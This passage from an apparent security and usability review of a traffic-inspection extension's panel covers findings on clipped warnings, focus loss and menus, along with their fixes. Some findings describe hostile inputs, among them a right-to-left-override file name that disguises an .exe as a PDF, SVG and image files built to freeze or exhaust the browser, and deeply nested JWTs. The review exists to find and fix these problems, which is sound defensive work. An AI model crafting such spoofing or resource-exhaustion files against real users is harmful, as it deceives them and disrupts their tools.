Ordinary tokens are cheap: 4 000 tokens in 4.3 MB show in 25 ms, 80 tokens of 60 KB in 477 ms (201 ms without decoding).

Fix: while rendering, only decide whether it is a JWT (shape, and a small header that parses); decode and format the
claims when "Decode" is pressed. Limit depth (e.g. 100) and the formatted length in `readSegment`, else show the claims
unformatted.

#### 3 (LOW-MED) One warning alone can't be read in full — reproduced

`more` is false for a single warning, so there is no toggle, while `.attention:not(.open) .warning-text` is one
ellipsised line. The banner's `title` is `WARNING_TITLE[kind]`. `node attention.mjs`, a 143-character text:

| width | 0.16.0 | 0.17.0 |
|---|---|---|
| 1400 | whole | whole |
| 900 | whole | 96 % |
| 700 | whole | 73 % |
| 500 | whole | 49 % |

The host's own texts are up to 200 characters, and the end is what matters: `nativeTrustText` ends in "Routing is off for
this session.", `nativeRouteText` in "HTTPS needs the app to trust the Flutter Intercept CA." (`extension/src/vm/core.ts`).

Fix: let a lone warning wrap (it is the only line), or offer "Details" whenever the text is cut. Put the text in `title`.

#### 4 (LOW-MED) The approval line hides the reason — reproduced

Name and reason are one text run, cut at the end, so the reason goes first. `node attention.mjs`, checked by the position
of the target host's glyphs: with the name "Search to staging", "staging.shop.example.com" is visible at 1400 px but not
at 900 or 700 px (`attention-700.png`: "Search to staging — it send…"). Below 640 px the text wraps and is complete.
0.16.0 showed everything at each of these widths.

A hostile file can widen that range with a long name. The host shortens names to 80 characters (`rules/policy.ts:34`);
with one of that length the line is whole at 1400 px and cut at 1200, 1100, 1000 and 900 px (`node approval80.mjs`).
(`attention.mjs` also tries 255 characters, which the host never sends: ignore that column.) From the code, approving asks
again in the editor and names each rule, which is why this is not MED.

The line's `title` does not help: it is the general explanation, without the name or the reason.

Fix: put name and reason in separate flex items; shrink the name first (`min-width: 0`), never the reason, and wrap to a
second line if needed. Add name and reason to the `title`.

#### 5 (LOW) Warnings hidden behind an approval — reproduced

With one pending approval and "Requests from background isolate "x" are not intercepted.", no `.warning-text` is rendered
at any width; the toggle reads "Show all (2)". 0.16.0 showed both. §25.1 only promises that the first item is readable, so this
follows the contract, but someone who leaves a shared rule unapproved never learns that requests are missing.

Fix: say it in the toggle ("+1 warning"), or show the first warning on its own line below the approval.

#### 6 (LOW) The Issues dialog re-opens and steals focus — reproduced

`IssuesControl` returns `null` without issues but keeps `open === true`. `node issues.mjs`, first line: open the dialog,
send `trafficIssues: []` (dialog gone, focus on `<body>`), focus the filter field, send one issue: the dialog is back and the
active element is `H2#issues-title`. What is typed next is lost. The existing test checks only that the dialog closes.

Fix: set `open` to false when the list becomes empty, and move the focus to the filter field if it was in the dialog.

#### 7 (LOW) Detail menus are clipped — reproduced

`.detail` is now a scroll container (`overflow-y: auto; overflow-x: hidden`), so the absolutely positioned menus in its
header no longer extend past it. `node low.mjs`, items whose centre can be hit, 0.16.0 → 0.17.0:

| panel | More rules | Copy as | Generate |
|---|---|---|---|
| 1400×260 | 3/3 → 2/3 | 3/3 → 2/3 | 2/2 → 2/2, 35 px past the right edge |
| 520×260 | 3/3 → 1/3 | 3/3 → 1/3 | 2/2 → 0/2, 69 px past the right edge |
| 520×480 | 3/3 → 1/3 | not comparable | not comparable |
| 700×360 | 3/3 → 2/3 | 3/3 → 2/3 | 2/2 → 2/2 |

("Not comparable": the harness had selected a different exchange.) The pane can scroll down to the clipped rows, but not
sideways. Whether arrow keys always bring the next item into view was not checked.

Fix: position these menus with `position: fixed` from the button's rectangle (as `at` does for the context menu), and open
them upwards or leftwards when there is no room.

#### 8 (LOW) The Issues dialog in a small panel — reproduced

The dialog hangs below the toolbar with `max-height: 60vh`, whatever is left. `node issues.mjs`, six issues:
- 520×260: the dialog spans 151 – 307 px of 260; its last 47 px can't be scrolled to with the mouse.
- 340×260: it spans 229 – 385 px. Focusing its last button scrolled `#root` by 125 px; after Esc `#root` stayed 73 px down, so
  the views row is out of sight (`issues-340x260.png`). `#root` has `overflow: hidden`, so the mouse can't bring it back.
- 1100×260 and 340×600: fine.

Fix: limit the height to the space below the toolbar, or make it `position: fixed; inset` in low panels; use
`overflow: clip` on `html, body, #root` so focus can't scroll them.

#### 9 (LOW) "Show all" loses the focus — reproduced

`node parts.mjs text 1000`: focus the button, press it, `document.activeElement` is `BODY`. Fix: focus part 101, or the list.
The filter chips also remove themselves on click (`Issues.tsx:116`); there it is from the code, not run.

#### 10 (LOW) Names that mislead — reproduced

`node spoof.mjs`, `spoof1.png`, `spoof2.png`.
- `/files/invoice%E2%80%AEfdp.exe` answered as PDF: the card reads "invoiceexe.pdf", and "Open" / "Save…" carry the raw
  character in their accessible names. `Content-Disposition` names go through the parser's cleaning; URL names don't.
- `name="\u200b"`, or `\u3164\u115f\u2800`: truthy, so an empty bold name and buttons called "Save… ". Bidi controls in part
  names are removed as intended.

The host makes its own file name when saving, so this only affects what is read on screen.

Fix: use one cleaning function for both sources, extended with zero-width and filler characters; when nothing visible
is left, treat the name as absent.

#### 11 (INFO)

- **11a** `.tb-word` is hidden at ≤ 980 px, and with it Export's "(N)" (`Toolbar.tsx:224`), the only visible sign that Export covers
  the filtered requests. It stays in the accessible name and the tooltip. Keep the number outside `.tb-word`.
- **11b** A 600-character part type makes the body 3966 px wide in a 491 px pane; the buttons stay in place. Add
  `overflow-wrap: anywhere` (`BodyPreview.tsx:145`).
- **11c** At 340 px "Auth" lies outside the views row, which scrolls without a scrollbar (`styles.css:300`). §25.1 says
  rows wrap. It was out of view in 0.16.0 too.
- **11d** `node img.mjs 20000 1`: a 48 KB PNG of 20 000 × 20 000 raised Chrome's total from 947 to 3116 MB; nothing blocked. 0.16.0
  previewed PNG as well. 100 images of 8 000 × 8 000 in one multipart body: +446 MB.
- **11e** **Emulated, not proven.** `.detail` is now a size container. If the host's Chromium applies layout containment to size
  containers, as I believe older versions did, the JSON field menu (`position: fixed`) is placed relative to the pane.
  With `contain: layout` added by hand, a right-click at x = 687 opened the menu at x = 890 (`menu.mjs`). Chrome 159
  is not affected. Check on the oldest supported VS Code (1.90).

### Checked, fine

Run in Chrome 159:
- **SVG isolation**: a file with `onload`, `<script>`, `@import`, `@font-face`, external `<image>` / `<use>`, `<foreignObject>` with an
  iframe and an `onerror` image: no script ran, and a local server that every URL pointed to got no request (`svg.mjs net`).
- **Many parts**: 1 000 parts of 4.7 MB show in 49 ms, "Show all" takes 200 ms, and new exchanges streaming in cost
  one frame each with the pane open, as with it closed (`parts.mjs`).
- **Issues dialog**: Esc closes it and returns the focus to the count.
- **Low panels in general** are better than 0.16.0: at 1400×480 the Resume / Abort buttons are visible (0.16.0: hidden).
  At 260 – 360 px high, and at 520×480, they are below the fold in both versions.

Read in the code only:
- Both CSPs allow `img-src data:` without `blob:` or remote hosts, and scripts by nonce only.
- Decoded tokens are held in component state; `toPersisted` has no field for them, and `Jwt.tsx` posts and copies nothing.
- `restore` accepts 0.16.0 state without `hiddenIssues`, and filters non-strings out of it; `compareId` is not saved.
- An issue filter or compare selection whose requests are gone is dropped on `snapshot`, `removed` and `cleared`.
- List, status line and Export read the same `useShown()` array, and its memo has every input of `filterExchanges`.

### Not checked

- **Contrast** in the bundled themes, high contrast, and reduced motion. One place to look at: `.rule-buttons` at 65 % opacity
  when the row is neither hovered nor focused.
- **Feature loss, systematically**: I compared 0.16.0 and 0.17.0 at a few sizes in the Traffic view only. Not covered: the Rules,
  Collections, Recordings and Auth views, the splitter, shortcuts, focus order, certificate and gRPC banners.
- **Status line**: items no longer shrink; the row scrolls without a scrollbar, so the last ones can be out of view. Seen at 700
  and 1100 px; which items (LAN, agent, certificates) are affected was not established.
- **Export with an issue filter, end to end**: read, not run. The same for issue filters across reload and a second window.
- **Decoded tokens in messages, clipboard and logs**: read, not observed at run time.
- **Screen readers** and live-region announcements; arrow keys inside clipped menus.
- **Real hosts**: VS Code's webview (including 1.90), JCEF, the sidecar page. Whether a frozen panel affects the rest of the IDE
  is unknown.
- The pause editor's draft preview and compare actions: read, not driven.

### Fixes of part 2 (2026-12-25)

Every finding was fixed except the points named below. The probes above were run again on the fixed panel, in headless Chrome 159.

| # | What changed | Regression test (`packages/webview/test`) |
|---|---|---|
| 1 | `src/svg.ts` works out how many elements an SVG adds up to before it is drawn, and refuses more than 20 000 repeated ones, or anything it can't follow (entities, an SVG inside, CSS escapes, other encodings, animated references). The body or part shows the reason and keeps its source. Counting `<use>`, as proposed, is not enough: 43 of them on 14 levels add up to 4.8 million, and nested `marker`, `mask`, `clip-path`, `pattern` and SVG-in-SVG images froze Chrome too. The parts of one body share the limit. Probe: 6 levels, longest block 52 ms, as with a harmless file; 13 hostile files refused in under 1 ms each; of 6 000 SVG files on the development machine only one that isn't valid XML was refused. | `svg`, `preview` "pictures that would take too much" |
| 2 | While rendering, only a token's header (up to 16 KB) is read; the claims on "Decode". Claims deeper than 40 levels are shown as sent. Probe: 40 tokens of depth 4 000 and 12 of depth 15 000 are shown. | `jwt`, `components-v17` "nothing but the header is read…" |
| 3 | A warning alone wraps, and is in its tooltip in full. Probe: whole at 1400, 900, 700 and 500 px. | `components-v17` "a warning alone is shown whole" |
| 4 | Only the name is cut (36 characters); the reason always wraps. Name and reason are in the tooltip. Probe: whole at 1400 – 500 px, also with an 80-character name. | `components-v17` "only the name of a waiting rule…" |
| 5 | "+1 warning" next to the approval, as a status, with the texts in its tooltip. | `components-v17` "warnings behind an approval…" |
| 6 | The list closes when the last issue goes; the focus moves to the filter field. | `components-v17` "closes with Escape…" |
| 7 | Every menu is a popover in the browser's top layer, placed in the panel (above or to the left where there is no room). Probe: every item can be reached at all five sizes. | browser probe only |
| 8 | The list gets the height that is left, or covers the toolbar in a low panel; `#root` can't be scrolled by the focus. Probe: inside the panel at 340×260, 520×260, 1100×260 and 340×600; nothing shifted after Esc. | browser probe only |
| 9 | The focus goes to part 101; a filter chip leaves it in the filter field. | `components-v17` |
| 10 | One `cleanName` (`proxy/src/multipart.ts`) for part names, file names and names from the URL: also removes characters without a width, and gives "no name" when nothing visible is left. Joiners between letters stay. | `preview`, `proxy/test/multipart` |
| 11 | a: the number stays. b: long types wrap. c: the views fit at 340 px, else wrap. d: PNG, GIF and WebP images over 100 megapixels are named, not decoded. e: fixed with 7; with `contain: layout` added by hand the menu opens where it was clicked. | `preview` |

**Checked after the review** (it was open under "Not checked"):
- **Contrast**: text below 4.5:1 in all views, 0.16.0 → now: dark 10 → 8, light 53 → 33, high contrast 4 → 0, IntelliJ light 70 → 46,
  IntelliJ dark 74 → 71. What is left are mostly the theme's own colours (muted text, status colours).
  The labels of tabs and toggles, badges, switched-off rules and the rules' buttons were made stronger for it.
- **Status line**: LAN, upstream proxy and agent come right after the proxy's port. One line that scrolls in low panels, two from
  500 px height.
- **Feature loss**: `ui-inventory.test.tsx` covers all five views and the details in 28 states.

**Not changed:** a JPEG or AVIF of very many pixels is still decoded (it is larger as a file, too). An SVG that is just below the limit
with masks on a large area can take about a second to paint; the panel stays usable meanwhile.

**Still open:** real hosts (VS Code 1.90, JCEF, the sidecar page), screen readers.
